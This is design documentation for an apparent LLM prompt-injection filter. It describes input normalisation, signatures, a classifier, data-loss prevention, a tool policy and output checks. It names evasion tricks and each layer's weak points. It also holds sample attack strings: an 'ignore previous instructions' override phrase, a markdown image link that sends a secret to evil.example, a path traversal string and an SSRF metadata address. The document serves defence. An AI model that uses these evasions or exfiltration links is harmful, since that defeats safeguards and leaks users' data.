# How each layer works

Each part below says what the layer does, why it is done that way, and where it fails. Knowing where a control fails is most of security engineering.

## 1. Clean the text

File: `portcullis/normalize.py`

**What.** Produces several *views* of a message and passes all of them on: the cleaned text, decoded passages, joined-up spaced letters.

**Why.** A filter that searches for "ignore previous instructions" does not see it in `SWdub3JlIHByZXZpb3Vz...`. The model can often decode that. When the checker and the target read the same input differently, there is a gap to attack. This is called a **parser differential**, and it appears in web firewalls, email filters and antivirus too.

| Disguise | How it works | How we undo it |
|---|---|---|
| Base64, hex, URL encoding, ROT13 | Same text, different alphabet | Decode, keep only readable results, repeat twice |
| Zero-width characters | Invisible characters split a word | Remove them |
| Unicode tag characters | A whole hidden message that shows nothing on screen | Decode it and flag it strongly |
| Homoglyphs | Cyrillic "о" looks like Latin "o" | Map to Latin, only in words that mix alphabets |
| Full-width letters | `ｉｇｎｏｒｅ` | Unicode NFKC normalisation |

**Why only mixed words?** A Russian customer writes Russian. Flagging every Cyrillic letter would block real people, so only a word containing both alphabets counts.

**Where it fails.** New encodings, text inside images, or "say it as a poem". We also stop after two decoding rounds, because unlimited decoding lets an attacker use up our CPU.

## 2. Signatures

File: `portcullis/rules.py`

**What.** Regular expressions for known attack wording. Each has an identifier, a score and a written reason.

**Why.** They are quick, they do the same thing every time, and an analyst can see exactly why one fired. Antivirus and intrusion detection systems started the same way.

**Why the repeats are limited.** A careless pattern can take minutes on a crafted input. That is **ReDoS**, regular expression denial of service. Every repeat here has an upper limit, and `test_no_regex_blowup` sends hostile inputs to check it.

**Where it fails.** Any new phrasing. That is the reason for layer 3.

## 3. Classifier

Files: `scripts/train.py`, `portcullis/model.py`

**What.** Logistic regression over TF-IDF features, trained on 2,102 public prompts labelled attack or normal.

- **Feature:** a number that describes the text. Here, how often short pieces of it appear.
- **N-gram:** a run of neighbouring items. We use 1 to 2 words and 3 to 5 characters. Characters help with misspellings.
- **TF-IDF:** counts a piece more if it is frequent in this text and rare overall. "The" counts for little, "jailbreak" for a lot.
- **Logistic regression:** gives each piece a weight, adds them up, and turns the total into a probability from 0 to 1.

**Why not a large neural network?** This runs in about a millisecond on a CPU, needs no GPU, and can show which words pushed the score. A fine-tuned transformer would probably catch more. It is the obvious next step, and it would have to beat these numbers to earn its cost.

**Why the model is a JSON file.** Python models are often saved with `pickle`, and loading a pickle can run code hidden in it. That is a real **supply chain** risk. Ours is plain numbers, and its SHA-256 hash is checked before use. The hash sits beside the file, so it catches damage or a careless swap. An attacker who can change both files needs a signature to stop them.

**Where it fails.** Prompts unlike its training data, and mostly in languages other than English and German.

## 4. Data guard

File: `portcullis/dlp.py`

**What.** Finds keys, tokens, card numbers and personal data, and replaces them with labels such as `[PAYMENT CARD NUMBER]`. This is **data loss prevention (DLP)**.

**Why checksums.** Sixteen digits may be a card or a parcel number. Real cards satisfy the **Luhn** formula, and Japan's My Number has its own check digit. Testing them removes most false alarms.

**A choice worth noticing.** Email addresses and phone numbers stay visible to the model, because support work needs them. They are always masked in the log. Privacy law calls this **data minimisation**: each place gets only what it needs.

**Where it fails.** Secrets with no fixed shape, such as "the code is my dog's name".

## 5. Policy

Files: `policy.yaml`, `portcullis/policy.py`

**What.** Decides whether a tool may run. It uses no AI, so it cannot be persuaded.

| Rule | Attack it stops |
|---|---|
| Only listed tools exist | The model invents or is told to use another tool |
| Roles per tool | A customer asks for a refund tool meant for admins |
| Approved domains, public addresses only | **SSRF**: making our server open internal addresses, such as cloud keys at 169.254.169.254 |
| Files only below one folder | **Path traversal**: `../../etc/passwd` |
| Limits on amounts | A fooled assistant refunds 9,000 |
| No high-risk action once outside text is attached | A poisoned email triggers a payment |

The last rule is **taint tracking**. Outside text marks the whole request as tainted, and tainted requests cannot send or change anything. We do not need to recognise the attack. In red-team case 23 the document holds no suspicious words at all, and the refund is still refused.

**Where it fails.** Harmful actions inside the limits, for example an admin's own bad refund of 150. The address check reads the name in the URL, not the address it resolves to. A real fetcher must also check the resolved IP when it connects, or **DNS rebinding** gets around it.

## On the way out

- **Canary:** a fake secret planted in the system prompt. If it appears in a reply, the prompt leaked, and we stop the reply.
- **Outside images:** `![x](https://evil.example/?d=SECRET)` makes the browser send the data without a click. Unapproved addresses are blocked.
- **Active HTML:** model output is untrusted input to the browser. Showing it raw can cause **XSS**, cross-site scripting.

## How the scores combine

Each finding has a score from 0 to 1. They are joined with **noisy-OR**: `risk = 1 - (1-a)(1-b)(1-c)...`. Two weak signs of 0.5 make 0.75, and the total never passes 1. At 0.80 the message is blocked. From 0.50 it passes but is marked for review. Real findings are not fully independent, so read the result as a ranking, not a true probability.
